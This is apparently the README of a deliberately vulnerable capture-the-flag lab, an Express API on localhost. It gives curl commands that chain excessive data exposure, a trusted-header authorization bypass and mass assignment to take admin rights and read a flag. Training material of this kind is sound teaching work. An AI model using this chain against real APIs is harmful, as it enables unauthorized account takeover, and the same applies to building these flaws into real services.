# VendorAPI — Boss App

**Category:** 07-api
**Stack:** Node.js / Express
**Port:** 15000

---

## Scenario

VendorAPI manages vendor accounts alongside an internal `ops-bot`
service account. Three API security techniques chain together — each
stage unlocked by something the previous stage leaked:

```
Stage 1 (Excessive Data Exposure)  → a profile lookup leaks the
                                      ops-bot's internal API key
Stage 2 (BFLA, trusted header      → the leaked key unlocks a
         with no real gateway)       privileged update endpoint
Stage 3 (Mass Assignment,          → that same endpoint has zero
         same endpoint)              field restriction at all
```

## Quick Start

```bash
chmod +x run.sh
./run.sh   # port 15000
```

## Attack Chain

### Stage 1 — Excessive Data Exposure

```bash
curl -s -X POST http://localhost:15000/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:15000/login -H 'Content-Type: application/json' -d '{"username":"attacker"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s http://localhost:15000/api/profile/1 -H "Authorization: Bearer $TOKEN"
```

Note the `internalApiKey` in the response — a field the UI never
shows, but the API happily returns anyway.

### Stage 2 + 3 — BFLA (trusted header) into Mass Assignment

The same endpoint that's gated behind the leaked key has no field
restriction at all once you're past that gate — set anything you want,
including your own role.

```bash
curl -s -X PUT http://localhost:15000/api/users/<your own id> \
  -H "Authorization: Bearer $TOKEN" \
  -H "X-Ops-Key: <leaked internalApiKey>" \
  -H 'Content-Type: application/json' \
  -d '{"role":"admin"}'
```

### Final — read the flag as your now-admin self

```bash
curl -s http://localhost:15000/api/admin/flag -H "Authorization: Bearer $TOKEN"
```

**FINAL FLAG:** `VAB{excessive_exposure_bfla_trusted_header_mass_assignment_chain}`

---

## Progress Check

```bash
curl -s http://localhost:15000/api/chain-status
```

## Chain Summary

```
[Stage 1]  Excessive Data Exposure — a profile endpoint returns the
           full internal record, not just the fields the UI displays
    ↓
[Stage 2]  Broken Function Level Authorization — a privileged endpoint
           trusts a client-settable header meant to be enforced by a
           gateway that was never actually put in front of this service
           (gated behind the Stage 1 leaked key)
    ↓
[Stage 3]  Mass Assignment — the same endpoint, once reached, copies
           every field from the request body onto the target record
           with no allowlist at all
```

None of these three bugs is exotic on its own — each is a simple,
common oversight. Chained together, a read-only information leak turns
into full account takeover.
